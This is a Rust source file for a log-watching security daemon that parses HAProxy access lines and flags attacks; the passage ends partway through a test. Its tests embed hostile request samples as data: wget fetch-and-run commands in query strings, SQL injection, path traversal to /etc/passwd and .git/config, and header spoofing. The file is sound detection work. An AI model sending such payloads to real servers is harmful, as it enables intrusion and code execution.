//! Zero-regex byte-level HAProxy access-log parser.

use crate::signatures::{
    classify_raw_path, normalize_path, truncate_chars, unquote_strict, SignatureEngine,
    MAX_HOST_LENGTH, MAX_USER_AGENT_LENGTH,
};
use serde::Serialize;
use std::borrow::Cow;

/// How much of a method is kept: a client can send any length.
pub const MAX_METHOD_LENGTH: usize = 32;

/// One parsed HAProxy access-log line, matching Python `guardd.parser.ParsedRequest`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ParsedRequest {
    pub client_ip: String,
    pub status: u16,
    pub frontend: String,
    pub backend: String,
    pub method: String,
    pub path: String,
    pub host: String,
    pub bad_request: bool,
    pub query_flag: String,
    pub path_flag: String,
    pub observation_flags: Vec<String>,
    pub ts: i64,
    pub request_id: String,
    pub bytes_out: u64,
    pub duration_ms: i64,
    pub response_ms: i64,
    pub times: String,
    pub term: String,
    pub ban_reason: String,
    pub user_agent: String,
    pub authenticated_user: String,
    pub protocol: String,
}

impl ParsedRequest {
    /// True when HAProxy itself refused the client for identity (401 on `<NOSRV>`, 403, 451).
    pub fn denied_by_gateway(&self) -> bool {
        match self.status {
            403 | 451 => true,
            401 => self.backend.ends_with("/<NOSRV>"),
            _ => false,
        }
    }

    /// True when the frontend answered an error itself, before any backend
    /// was chosen (`fe_https/<NOSRV>` with 4xx/5xx): the request named no
    /// site HAProxy serves, or was refused on the way to one. Not the
    /// gateway's own redirects (301 to https, 302 to the sign-in page), and
    /// not a 503 from a chosen backend with no server up (`be_x/<NOSRV>`).
    /// Nor the refusals that say nothing about the name asked for: a
    /// zero-trust 401 (not signed in), a 429 (rate limits), the
    /// frontend's 503 (sign-in service not answering), the answers to a
    /// banned address, and a request the client gave up on (`C...`).
    pub fn refused_by_frontend(&self) -> bool {
        if self.status < 400
            || matches!(self.status, 401 | 429 | 503)
            || !self.ban_reason.is_empty()
            || self.term.starts_with('C')
        {
            return false;
        }
        let Some(proxy) = self.backend.strip_suffix("/<NOSRV>") else {
            return false;
        };
        proxy == self.frontend.trim_end_matches('~')
    }
}

/// The fields every HTTP access line starts with; `remainder` is the rest,
/// from the termination state on.
struct AccessHead<'a> {
    client_ip: &'a str,
    stamp: &'a str,
    frontend: &'a str,
    backend: &'a str,
    times: &'a str,
    status: u16,
    bytes_out: u64,
    remainder: &'a str,
}

fn access_head(line: &str) -> Option<AccessHead<'_>> {
    let trimmed = line.trim();
    if trimmed.is_empty() {
        return None;
    }
    let text = strip_syslog_prefix(trimmed);

    // 1. Client IP + ":<port>"
    let (client_ip, rest) = parse_client_and_port(text)?;
    let rest = skip_ws_required(rest)?;

    // 2. "[<stamp>]"
    let rest = rest.strip_prefix('[')?;
    let close_bracket = memchr::memchr(b']', rest.as_bytes())?;
    let stamp = &rest[..close_bracket];
    let rest = skip_ws_required(&rest[close_bracket + 1..])?;

    // 3. frontend, backend, times, status, bytes
    let (frontend, rest) = next_token(rest)?;
    let rest = skip_ws_required(rest)?;
    let (backend, rest) = next_token(rest)?;
    let rest = skip_ws_required(rest)?;
    let (times, rest) = next_token(rest)?;
    let rest = skip_ws_required(rest)?;
    let (status_tok, rest) = next_token(rest)?;
    let status = parse_status(status_tok)?;
    let rest = skip_ws_required(rest)?;
    let (bytes_tok, rest) = next_token(rest)?;
    let bytes_out = parse_bytes(bytes_tok)?;
    let remainder = skip_ws_required(rest)?;
    Some(AccessHead {
        client_ip,
        stamp,
        frontend,
        backend,
        times,
        status,
        bytes_out,
        remainder,
    })
}

/// True for an HTTP access line `parse_access_line` found no request in:
/// a request nothing looked at. A TCP or plain HAProxy line is not one.
pub fn is_unread_access_line(line: &str) -> bool {
    access_head(line).is_some_and(|h| h.times.split('/').count() == 5)
}

/// HAProxy writes a double quote, a control character and any byte that is
/// not ASCII in a request target as `#XX`: turned into the `%XX` they mean,
/// so nobody after this reads them as the start of a fragment. `#23`
/// becomes the `#` it stands for: a fragment here, as in the path shield.
/// An escape cut off at the log line limit stays as it is.
fn unescape_logged_uri(uri: &str) -> Cow<'_, str> {
    if memchr::memchr(b'#', uri.as_bytes()).is_none() {
        return Cow::Borrowed(uri);
    }
    let mut out = String::with_capacity(uri.len());
    let mut rest = uri;
    while let Some(pos) = rest.find('#') {
        out.push_str(&rest[..pos]);
        rest = &rest[pos + 1..];
        let code = rest.as_bytes().get(..2);
        if code == Some(b"23") {
            out.push('#');
            rest = &rest[2..];
        } else if code.is_some_and(|c| c.iter().all(u8::is_ascii_hexdigit)) {
            out.push('%');
        } else {
            out.push('#');
        }
    }
    out.push_str(rest);
    Cow::Owned(out)
}

/// A method is any HTTP token: HAProxy passes them all on to the site.
pub fn is_http_token(text: &str) -> bool {
    !text.is_empty()
        && text
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(&b))
}

/// Parse one HAProxy access-log line without regular expressions.
pub fn parse_access_line(line: &str, sigs: &SignatureEngine) -> Option<ParsedRequest> {
    let AccessHead {
        client_ip,
        stamp,
        frontend,
        backend,
        times,
        status,
        bytes_out,
        remainder,
    } = access_head(line)?;
    let ts = parse_stamp(stamp);
    let term = next_token(remainder).map(|(t, _)| t).unwrap_or("");

    // 4. Tail: "<METHOD> <URI> HTTP/<ver>", a request line HAProxy cut at
    //    its log line limit (no protocol: left empty), or "<BADREQ>".
    let tail = parse_access_tail(remainder).or_else(|| parse_cut_tail(remainder));
    let Some((tail_start, method, uri, protocol)) = tail else {
        let trimmed = remainder.trim_end();
        if let Some(before_badreq) = trimmed.strip_suffix("<BADREQ>") {
            let request_id = find_labelled_field(before_badreq, "id=").unwrap_or("");
            let ban_reason = find_ban_reason(before_badreq);
            return Some(ParsedRequest {
                client_ip: client_ip.to_string(),
                status,
                frontend: frontend.to_string(),
                backend: backend.to_string(),
                method: String::new(),
                path: String::new(),
                host: String::new(),
                bad_request: true,
                query_flag: String::new(),
                path_flag: String::new(),
                observation_flags: Vec::new(),
                ts,
                request_id: request_id.to_string(),
                bytes_out,
                duration_ms: 0,
                response_ms: -1,
                times: String::new(),
                term: term.to_string(),
                ban_reason: ban_reason.to_string(),
                user_agent: String::new(),
                authenticated_user: String::new(),
                protocol: String::new(),
            });
        }
        return None;
    };
    let uri = unescape_logged_uri(uri);
    let uri = uri.as_ref();

    // Only parse labelled metadata before the request line: the URI is client-controlled.
    let prefix = &remainder[..tail_start];
    let request_id = find_labelled_field(prefix, "id=").unwrap_or("");
    let ban_reason = find_ban_reason(prefix);
    let raw_ua = find_labelled_field_allow_empty(prefix, "ua=").unwrap_or("");
    let user_agent = if raw_ua == "-" {
        String::new()
    } else {
        truncate_chars(raw_ua, MAX_USER_AGENT_LENGTH).to_string()
    };

    let host_raw = find_labelled_field(prefix, "host=");
    let host = match host_raw {
        Some(h) if h != "-" && h != "{}" => authority_host(h),
        _ => extract_host(uri),
    };

    let path = normalize_path(uri);
    let query_flag = sigs.classify_query(uri).to_string();
    let path_flag = classify_raw_path(uri).to_string();
    let observation_flags = sigs
        .observation_flags(uri)
        .into_iter()
        .map(String::from)
        .collect();
    let authenticated_user = authenticated_username(prefix);

    Some(ParsedRequest {
        client_ip: client_ip.to_string(),
        status,
        frontend: frontend.to_string(),
        backend: backend.to_string(),
        method: truncate_chars(method, MAX_METHOD_LENGTH).to_string(),
        path,
        host,
        bad_request: false,
        query_flag,
        path_flag,
        observation_flags,
        ts,
        request_id: request_id.to_string(),
        bytes_out,
        duration_ms: total_time(times),
        response_ms: response_time(times),
        times: truncate_chars(times, 40).to_string(),
        term: term.to_string(),
        ban_reason: ban_reason.to_string(),
        user_agent,
        authenticated_user,
        protocol: protocol.to_string(),
    })
}

/// Extract host from an absolute-form HTTP/2 target (`http://` or `https://`).
pub fn extract_host(value: &str) -> String {
    let rest = if let Some(r) = value.strip_prefix("https://") {
        r
    } else if let Some(r) = value.strip_prefix("http://") {
        r
    } else {
        return String::new();
    };
    let authority_end = rest
        .bytes()
        .position(|b| matches!(b, b'/' | b'?' | b'#'))
        .unwrap_or(rest.len());
    let mut authority = &rest[..authority_end];
    if let Some(at) = authority.rfind('@') {
        authority = &authority[at + 1..];
    }
    authority_host(authority)
}

fn authority_host(authority: &str) -> String {
    let literal = authority.trim();
    let host_slice = if let Some(bracketed) = literal.strip_prefix('[') {
        let Some((host, suffix)) = bracketed.split_once(']') else {
            return String::new();
        };
        if !suffix.is_empty() && !suffix.strip_prefix(':').is_some_and(valid_port) {
            return String::new();
        }
        if host.parse::<std::net::Ipv6Addr>().is_err() {
            return String::new();
        }
        host
    } else if literal.parse::<std::net::Ipv6Addr>().is_ok() {
        literal
    } else {
        match literal.rsplit_once(':') {
            Some((host, port)) if valid_port(port) => host,
            Some(_) => return String::new(),
            None => literal,
        }
    };
    let trimmed = host_slice.trim().trim_end_matches('.');
    let mut cleaned = String::with_capacity(trimmed.len().min(MAX_HOST_LENGTH));
    for c in trimmed.chars() {
        let code = c as u32;
        if code <= 0x1F || code == 0x7F {
            continue;
        }
        cleaned.push(c.to_ascii_lowercase());
        if cleaned.len() >= MAX_HOST_LENGTH {
            break;
        }
    }
    cleaned
}

fn valid_port(port: &str) -> bool {
    !port.is_empty() && port.bytes().all(|b| b.is_ascii_digit()) && port.parse::<u16>().is_ok()
}

/// Pure arithmetic HAProxy `%t` (`DD/Mon/YYYY:HH:MM:SS`) -> UTC Unix epoch seconds.
pub fn parse_stamp(value: &str) -> i64 {
    let b = value.as_bytes();
    if b.len() < 20
        || b[2] != b'/'
        || b[6] != b'/'
        || b[11] != b':'
        || b[14] != b':'
        || b[17] != b':'
    {
        return 0;
    }
    let Some(day) = parse_2digits(b[0], b[1]) else {
        return 0;
    };
    let Some(month) = parse_month(&b[3..6]) else {
        return 0;
    };
    let Some(year) = parse_4digits(&b[7..11]) else {
        return 0;
    };
    let Some(hour) = parse_2digits(b[12], b[13]) else {
        return 0;
    };
    let Some(minute) = parse_2digits(b[15], b[16]) else {
        return 0;
    };
    let Some(second) = parse_2digits(b[18], b[19]) else {
        return 0;
    };
    if !(1..=31).contains(&day) || hour > 23 || minute > 59 || second > 60 {
        return 0;
    }
    let days = days_from_civil(year as i64, month as u32, day);
    days * 86_400 + (hour as i64) * 3_600 + (minute as i64) * 60 + (second as i64)
}

/// Howard Hinnant's civil-to-days algorithm (UTC days since 1970-01-01).
#[inline]
fn days_from_civil(year: i64, month: u32, day: u32) -> i64 {
    let y = if month <= 2 { year - 1 } else { year };
    let era = if y >= 0 { y } else { y - 399 } / 400;
    let yoe = (y - era * 400) as u32;
    let m = month;
    let doy = (153 * (if m > 2 { m - 3 } else { m + 9 }) + 2) / 5 + day - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146_097 + (doe as i64) - 719_468
}

#[inline]
fn parse_2digits(a: u8, b: u8) -> Option<u32> {
    if a.is_ascii_digit() && b.is_ascii_digit() {
        Some(((a - b'0') as u32) * 10 + ((b - b'0') as u32))
    } else {
        None
    }
}

#[inline]
fn parse_4digits(s: &[u8]) -> Option<u32> {
    if s.iter().all(u8::is_ascii_digit) {
        Some(
            ((s[0] - b'0') as u32) * 1000
                + ((s[1] - b'0') as u32) * 100
                + ((s[2] - b'0') as u32) * 10
                + ((s[3] - b'0') as u32),
        )
    } else {
        None
    }
}

#[inline]
fn parse_month(m: &[u8]) -> Option<u8> {
    match m {
        b"Jan" => Some(1),
        b"Feb" => Some(2),
        b"Mar" => Some(3),
        b"Apr" => Some(4),
        b"May" => Some(5),
        b"Jun" => Some(6),
        b"Jul" => Some(7),
        b"Aug" => Some(8),
        b"Sep" => Some(9),
        b"Oct" => Some(10),
        b"Nov" => Some(11),
        b"Dec" => Some(12),
        _ => None,
    }
}

/// Strip rsyslog prefix: `^\S+\s+\S+\s+haproxy\[\d+\]:\s*`
fn strip_syslog_prefix(s: &str) -> &str {
    let Some((_, r1)) = next_token(s) else {
        return s;
    };
    let Some(r1) = skip_ws_required(r1) else {
        return s;
    };
    let Some((_, r2)) = next_token(r1) else {
        return s;
    };
    let Some(r2) = skip_ws_required(r2) else {
        return s;
    };
    let Some(after_hap) = r2.strip_prefix("haproxy[") else {
        return s;
    };
    let Some(close) = memchr::memchr(b']', after_hap.as_bytes()) else {
        return s;
    };
    if close == 0 || !after_hap[..close].bytes().all(|b| b.is_ascii_digit()) {
        return s;
    }
    let Some(after_colon) = after_hap[close + 1..].strip_prefix(':') else {
        return s;
    };
    after_colon.trim_start()
}

/// Parse `(\[[0-9A-Fa-f:]+\]|[0-9.]+):(\d+)` at the beginning of `s`.
fn parse_client_and_port(s: &str) -> Option<(&str, &str)> {
    let (tok, rest) = next_token(s)?;
    if let Some(after_open) = tok.strip_prefix('[') {
        let close = memchr::memchr(b']', after_open.as_bytes())?;
        let ip = &after_open[..close];
        if ip.is_empty() || !ip.bytes().all(|b| b.is_ascii_hexdigit() || b == b':') {
            return None;
        }
        let port = after_open[close + 1..].strip_prefix(':')?;
        if port.is_empty() || !port.bytes().all(|b| b.is_ascii_digit()) {
            return None;
        }
        Some((ip, rest))
    } else {
        let colon = memchr::memchr(b':', tok.as_bytes())?;
        let ip = &tok[..colon];
        let port = &tok[colon + 1..];
        if ip.is_empty()
            || !ip.bytes().all(|b| b.is_ascii_digit() || b == b'.')
            || port.is_empty()
            || !port.bytes().all(|b| b.is_ascii_digit())
        {
            return None;
        }
        Some((ip, rest))
    }
}

#[inline]
fn next_token(s: &str) -> Option<(&str, &str)> {
    if s.is_empty() {
        return None;
    }
    let b = s.as_bytes();
    let mut i = 0;
    while i < b.len() && !b[i].is_ascii_whitespace() {
        i += 1;
    }
    if i == 0 {
        None
    } else {
        Some((&s[..i], &s[i..]))
    }
}

#[inline]
fn skip_ws_required(s: &str) -> Option<&str> {
    let b = s.as_bytes();
    let mut i = 0;
    while i < b.len() && b[i].is_ascii_whitespace() {
        i += 1;
    }
    if i == 0 {
        None
    } else {
        Some(&s[i..])
    }
}

#[inline]
fn parse_status(tok: &str) -> Option<u16> {
    // HAProxy 2.6 writes -1 for a request the client gave up on.
    if tok == "-" || tok == "-1" {
        return Some(0);
    }
    if tok.len() == 3 && tok.bytes().all(|b| b.is_ascii_digit()) {
        tok.parse::<u16>().ok()
    } else {
        None
    }
}

#[inline]
fn parse_bytes(tok: &str) -> Option<u64> {
    if tok == "-" {
        return Some(0);
    }
    if !tok.is_empty() && tok.bytes().all(|b| b.is_ascii_digit()) {
        tok.parse::<u64>().ok()
    } else {
        None
    }
}

/// Find `(?:^|\s)<key>(\S+)` in `s`.
fn find_labelled_field<'a>(s: &'a str, key: &str) -> Option<&'a str> {
    let mut start = 0;
    while let Some(rel) = s[start..].find(key) {
        let pos = start + rel;
        if pos == 0 || s.as_bytes()[pos - 1].is_ascii_whitespace() {
            let val_start = pos + key.len();
            let rest = &s[val_start..];
            if let Some((tok, _)) = next_token(rest) {
                return Some(tok);
            }
        }
        start = pos + 1;
    }
    None
}

/// Find `(?:^|\s)<key>(\S*)` in `s` (allows empty value, matching `_UA_FIELD`).
fn find_labelled_field_allow_empty<'a>(s: &'a str, key: &str) -> Option<&'a str> {
    let mut start = 0;
    while let Some(rel) = s[start..].find(key) {
        let pos = start + rel;
        if pos == 0 || s.as_bytes()[pos - 1].is_ascii_whitespace() {
            let val_start = pos + key.len();
            let rest = &s[val_start..];
            let end = rest
                .bytes()
                .position(|b| b.is_ascii_whitespace())
                .unwrap_or(rest.len());
            return Some(&rest[..end]);
        }
        start = pos + 1;
    }
    None
}

fn find_ban_reason(prefix: &str) -> &str {
    const MARKER: &str = "ban_reason=\"";
    let mut start = 0;
    while let Some(rel) = prefix[start..].find(MARKER) {
        let pos = start + rel;
        if pos == 0 || prefix.as_bytes()[pos - 1].is_ascii_whitespace() {
            let rest = &prefix[pos + MARKER.len()..];
            let Some(end) = memchr::memchr(b'"', rest.as_bytes()) else {
                return "";
            };
            return truncate_chars(&rest[..end], 160);
        }
        start = pos + 1;
    }
    ""
}

/// Match `(?P<method>TOKEN)\s+(?P<uri>\S+)\s+(?P<proto>HTTP/[0-9.]+)\s*$` from the right.
fn parse_access_tail(remainder: &str) -> Option<(usize, &str, &str, &str)> {
    let trimmed = remainder.trim_end();
    if trimmed.is_empty() {
        return None;
    }
    let bytes = trimmed.as_bytes();

    // 1. proto token at end
    let proto_start = rfind_ws(bytes).map(|i| i + 1).unwrap_or(0);
    let proto = &trimmed[proto_start..];
    let ver = proto.strip_prefix("HTTP/")?;
    if ver.is_empty() || !ver.bytes().all(|b| b.is_ascii_digit() || b == b'.') {
        return None;
    }

    // 2. uri token before proto
    let before_proto = trimmed[..proto_start].trim_end();
    if before_proto.is_empty() {
        return None;
    }
    let uri_start = rfind_ws(before_proto.as_bytes())
        .map(|i| i + 1)
        .unwrap_or(0);
    let uri = &before_proto[uri_start..];
    if uri.is_empty() {
        return None;
    }

    // 3. method token before uri
    let before_uri = before_proto[..uri_start].trim_end();
    if before_uri.is_empty() {
        return None;
    }
    let method_start = rfind_ws(before_uri.as_bytes()).map(|i| i + 1).unwrap_or(0);
    let method = &before_uri[method_start..];
    if !is_http_token(method) {
        return None;
    }
    Some((method_start, method, uri, proto))
}

/// A request line HAProxy cut off at its log line limit: no trailing
/// "HTTP/x", so `parse_access_tail` cannot find where the URI ends. The
/// fields before `%r` are written by the template and hold no spaces (host
/// and user agent are reduced to one token), and `auth_user=` is the last
/// of them: the token after its value is the method, the rest is as much of
/// the URI as was logged. Dropping these lines hid any request long enough
/// to be cut -- exactly where long injections live.
fn parse_cut_tail(remainder: &str) -> Option<(usize, &str, &str, &str)> {
    let label = remainder.find(" auth_user=")? + 1;
    let value_end = remainder[label..].find(' ')? + label;
    let method_start = value_end + 1;
    let rest = &remainder[method_start..];
    let method_end = rest.find(' ')?;
    let method = &rest[..method_end];
    if !is_http_token(method) {
        return None;
    }
    let uri = rest[method_end + 1..].trim_end();
    if uri.is_empty() {
        return None;
    }
    // A URI holds no spaces: anything after one is the start of the
    // protocol the cut went through (" HTT").
    let uri = uri.split(' ').next().unwrap_or(uri);
    Some((method_start, method, uri, ""))
}

#[inline]
fn rfind_ws(b: &[u8]) -> Option<usize> {
    let mut i = b.len();
    while i > 0 {
        i -= 1;
        if b[i].is_ascii_whitespace() {
            return Some(i);
        }
    }
    None
}

/// Match `(?:^|\s)auth_user=([A-Za-z0-9_.~%+-]*)\s*$` at the end of `prefix`.
fn authenticated_username(prefix: &str) -> String {
    let trimmed = prefix.trim_end();
    if trimmed.is_empty() {
        return String::new();
    }
    let tok_start = rfind_ws(trimmed.as_bytes()).map(|i| i + 1).unwrap_or(0);
    let last_tok = &trimmed[tok_start..];
    let Some(raw) = last_tok.strip_prefix("auth_user=") else {
        return String::new();
    };
    if raw.is_empty() || raw == "-" {
        return String::new();
    }
    if !raw
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'~' | b'%' | b'+' | b'-'))
    {
        return String::new();
    }
    let Some(decoded) = unquote_strict(raw) else {
        return String::new();
    };
    if decoded.chars().count() <= 128 && decoded.chars().all(is_py_printable) {
        decoded
    } else {
        String::new()
    }
}

fn is_py_printable(c: char) -> bool {
    if c.is_control() {
        return false;
    }
    if c.is_whitespace() && c != ' ' {
        return false;
    }
    // Reject Unicode format / BiDi / invisible control characters that Python's str.isprintable() rejects.
    !matches!(
        c,
        '\u{00AD}'
            | '\u{061C}'
            | '\u{180E}'
            | '\u{200B}'..='\u{200F}'
            | '\u{2028}'..='\u{202F}'
            | '\u{2060}'..='\u{206F}'
            | '\u{FEFF}'
            | '\u{FFF9}'..='\u{FFFB}'
    )
}

/// Fourth field of `%TR/%Tw/%Tc/%Tr/%Ta`, or -1 when absent.
fn response_time(times: &str) -> i64 {
    let mut it = times.split('/');
    let Some(_) = it.next() else { return -1 };
    let Some(_) = it.next() else { return -1 };
    let Some(_) = it.next() else { return -1 };
    let Some(tr) = it.next() else { return -1 };
    let Some(_) = it.next() else { return -1 };
    if it.next().is_some() {
        return -1;
    }
    tr.parse::<i64>().unwrap_or(-1)
}

/// Last field of `%TR/%Tw/%Tc/%Tr/%Ta`, clamped at >= 0.
fn total_time(times: &str) -> i64 {
    let tail = times.rsplit('/').next().unwrap_or("");
    tail.parse::<i64>().unwrap_or(0).max(0)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn uri_cannot_spoof_host_id_or_ban_reason() {
        let sigs = SignatureEngine::builtin();
        let line = r#"2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 [12/Apr/2026:10:00:00.000] fe_https be_app/s1 0/0/1/2/3 200 123 ---- host=real.example id=real-id ua=Mozilla/5.0 GET /x?host=evil.example&id=fake&ban_reason="spoofed" HTTP/1.1"#;
        let parsed = parse_access_line(line, &sigs).expect("should parse");
        assert_eq!(parsed.host, "real.example");
        assert_eq!(parsed.request_id, "real-id");
        assert_eq!(parsed.ban_reason, "");

        let line_no_meta = r#"2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 [12/Apr/2026:10:00:00.000] fe_https be_app/s1 0/0/1/2/3 200 123 ---- GET /x?host=evil.example&id=fake&ban_reason="spoofed" HTTP/1.1"#;
        let parsed2 = parse_access_line(line_no_meta, &sigs).expect("should parse");
        assert_eq!(parsed2.host, "");
        assert_eq!(parsed2.request_id, "");
        assert_eq!(parsed2.ban_reason, "");
    }

    // HAProxy cuts a log line at its length limit, dropping the trailing
    // protocol: the request is still read, as far as it was logged.
    #[test]
    fn a_request_line_cut_by_haproxy_is_still_read() {
        let sigs = SignatureEngine::builtin();
        let head = "2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 \
                    [12/Apr/2026:10:00:00.000] fe_https~ be_app/s1 0/0/1/2/3 200 123 ---- \
                    1/1/0/0/0 0/0 id=abc host=app.example ua=curl/8.0 auth_user=- ";
        let long = format!("GET /search?q={}&x=;id", "a".repeat(700));
        let cut = format!("{head}{}", &long[..600]);
        let req = parse_access_line(&cut, &sigs).expect("a cut line is read");
        assert_eq!(req.method, "GET");
        assert!(req.path.starts_with("/search"));
        assert_eq!(req.protocol, "", "the protocol was cut off");
        assert_eq!(req.host, "app.example");
        assert_eq!(req.request_id, "abc");

        // What survived the cut is checked like any request.
        let attack = format!(
            "{head}GET /x?cmd=wget+http://198.51.100.1/a.sh{}",
            "b".repeat(900)
        );
        let req = parse_access_line(&attack, &sigs).expect("read");
        assert_eq!(req.query_flag, "fetch-and-run");

        // Cut inside the protocol: the fragment is not part of the URI.
        let mid = format!("{head}GET /long/{} HTT", "c".repeat(50));
        let req = parse_access_line(&mid, &sigs).expect("read");
        assert!(req.path.ends_with('c'), "{}", req.path);

        // A complete line is unchanged, and <BADREQ> is still a bad request.
        let whole = format!("{head}GET /ok HTTP/1.1");
        assert_eq!(
            parse_access_line(&whole, &sigs).unwrap().protocol,
            "HTTP/1.1"
        );
        let bad = format!("{head}<BADREQ>");
        assert!(parse_access_line(&bad, &sigs).unwrap().bad_request);
        // No method after the fields: not a request line, and counted.
        let junk = format!("{head}/only/a/path");
        assert!(parse_access_line(&junk, &sigs).is_none());
        assert!(is_unread_access_line(&junk));
        let tcp = "2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 \
                   [12/Apr/2026:10:00:00.000] ft_tcp bk_tcp/s1 1/0/212 212 -- 1/1/0/0/0 0/0";
        assert!(!is_unread_access_line(tcp), "a TCP line holds no request");
    }

    fn logged(request: &str) -> String {
        format!(
            "2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 \
             [12/Apr/2026:10:00:00.000] fe_https~ be_app/s1 0/0/1/2/3 200 123 ---- \
             1/1/0/0/0 0/0 id=abc host=app.example ua=curl/8.0 auth_user=- {request}"
        )
    }

    // HAProxy logs a quote as #22; the site gets it as sent.
    #[test]
    fn a_quote_in_the_url_does_not_hide_the_rest() {
        let sigs = SignatureEngine::builtin();
        let read = |request: &str| parse_access_line(&logged(request), &sigs).expect("read");

        let req = read("GET /#22/../.git/config HTTP/1.1");
        assert_eq!(req.path, "/.git/config");
        assert_eq!(sigs.classify_path(&req.path), "vcs");
        let req = read("GET /a#22/../../etc/passwd HTTP/1.1");
        assert_eq!(req.path_flag, "path-traversal");
        // The absolute form HTTP/2 is logged in.
        let req = read("GET http://h2.example/#22/../.git/config HTTP/2.0");
        assert_eq!(req.path, "/.git/config");
        assert_eq!(req.host, "app.example");
        // In the query: what follows the quote is looked at as well.
        let req = read("GET /x?a=#22&id=1+union+select+password+from+users HTTP/1.1");
        assert_eq!(req.observation_flags, ["observe:sql-injection"]);
        let req = read("GET /x?a=#22&cmd=;wget+http://192.0.2.1/a.sh HTTP/1.1");
        assert_eq!(req.query_flag, "fetch-and-run");
        // Bytes that are not ASCII are escaped the same way.
        assert_eq!(read("GET /caf#C3#A9 HTTP/1.1").path, "/caf\u{e9}");
        // An escaped '#' is a fragment, as the path shield reads it.
        assert_eq!(read("GET /.env#23x HTTP/1.1").path, "/.env");
        // Cut in the middle of an escape: what is there is kept.
        assert_eq!(read("GET /long/#22/name#2").path, "/long/\"/name");
        assert_eq!(read("GET /long/name#").path, "/long/name");
    }

    // HAProxy forwards any token as a method, so any token is a request.
    #[test]
    fn any_method_is_read() {
        let sigs = SignatureEngine::builtin();
        for method in ["get", "GO", "M-SEARCH", "GETGETGETGET", "RDG_OUT_DATA"] {
            for end in [" HTTP/1.1", ""] {
                let line = logged(&format!("{method} /.git/config{end}"));
                let req = parse_access_line(&line, &sigs).expect(method);
                assert_eq!(req.method, method);
                assert_eq!(req.path, "/.git/config");
                assert_eq!(req.protocol, end.trim());
            }
        }
        let long = "A".repeat(500);
        let req = parse_access_line(&logged(&format!("{long} /x HTTP/1.1")), &sigs).expect("read");
        assert_eq!(req.method.len(), MAX_METHOD_LENGTH);
    }

    // HAProxy 2.6 logs a request the client gave up on with status -1; it
    // reached the site all the same.
    #[test]
    fn a_request_given_up_on_is_read_on_haproxy_2_6() {
        let sigs = SignatureEngine::builtin();
        let line = "2026-04-12T10:00:00+00:00 gw haproxy[1]: 192.0.2.9:12345 \
                    [12/Apr/2026:10:00:00.000] fe_https be_app/s1 0/0/1/-1/604 -1 0 CD--- \
                    GET http://app.example/index.php?cmd=;wget+http://x.example/a.sh HTTP/2.0";
        let request = parse_access_line(line, &sigs).expect("should parse");
        assert_eq!(request.status, 0);
        assert_eq!(request.query_flag, "fetch-and-run");
    }

    // Only the frontend's own refusals name a host it does not serve: its
    // redirects and a chosen backend's 503 are not invalid-host evidence.
    #[test]
    fn frontend_refusal_excludes_redirects_and_backend_503() {
        let sigs = SignatureEngine::builtin();
        let line = |frontend: &str, backend: &str, status: u16| {
            format!(
                "2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 \
                 [12/Apr/2026:10:00:00.000] {frontend} {backend} 0/0/1/2/3 {status} 0 ---- \
                 GET /x HTTP/1.1"
            )
        };
        let refused = |frontend: &str, backend: &str, status: u16| {
            parse_access_line(&line(frontend, backend, status), &sigs)
                .expect("should parse")
                .refused_by_frontend()
        };
        assert!(refused("fe_https~", "fe_https/<NOSRV>", 400));
        assert!(refused("fe_https~", "fe_https/<NOSRV>", 404));
        assert!(refused("fe_http", "fe_http/<NOSRV>", 451));
        // The page or refusal a banned address gets, and a request the
        // client gave up on.
        let whole = line("fe_https~", "fe_https/<NOSRV>", 403);
        let banned = whole.replace("GET /x", "ban_reason=\"ALREADY_BANNED\" GET /x");
        let gone = whole.replace(" ---- ", " CR-- ");
        for text in [banned, gone] {
            let request = parse_access_line(&text, &sigs).expect("should parse");
            assert!(!request.refused_by_frontend(), "{text}");
        }
        assert!(
            !refused("fe_https~", "fe_https/<NOSRV>", 302),
            "sign-in redirect"
        );
        assert!(
            !refused("fe_http", "fe_http/<NOSRV>", 301),
            "https redirect"
        );
        assert!(!refused("fe_https~", "be_site/<NOSRV>", 503), "site down");
        assert!(
            !refused("fe_https~", "be_site/srv1", 404),
            "a site's own 404"
        );
        // Refusals that say nothing about the name asked for.
        assert!(!refused("fe_https~", "fe_https/<NOSRV>", 401), "zero trust");
        assert!(!refused("fe_https~", "fe_https/<NOSRV>", 429), "rate limit");
        assert!(
            !refused("fe_https~", "fe_https/<NOSRV>", 503),
            "sign-in down"
        );
    }

    #[test]
    fn ban_reason_requires_whitespace_boundary() {
        let sigs = SignatureEngine::builtin();
        let line = r#"2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 [12/Apr/2026:10:00:00.000] fe_https <NOSRV> 0/0/1/2/3 403 0 ---- xban_reason="not-real" GET / HTTP/1.1"#;
        let parsed = parse_access_line(line, &sigs).expect("should parse");
        assert_eq!(parsed.ban_reason, "");

        let real = r#"2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 [12/Apr/2026:10:00:00.000] fe_https <NOSRV> 0/0/1/2/3 403 0 ---- ban_reason="rate_limit" GET / HTTP/1.1"#;
        let parsed_real = parse_access_line(real, &sigs).expect("should parse");
        assert_eq!(parsed_real.ban_reason, "rate_limit");
    }

    #[test]
    fn authenticated_username_rejects_bidi_and_line_separator_chars() {
        let sigs = SignatureEngine::builtin();
        // %E2%80%AE = U+202E (RIGHT-TO-LEFT OVERRIDE), %E2%80%A8 = U+2028 (LINE SEPARATOR)
        for bad in ["alice%E2%80%AEbob", "alice%E2%80%A8bob", "alice%0Abob"] {
            let line = format!(
                "2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 [12/Apr/2026:10:00:00.000] fe_https be_app/s1 0/0/1/2/3 200 123 ---- auth_user={bad} GET / HTTP/1.1"
            );
            let parsed = parse_access_line(&line, &sigs).expect("should parse");
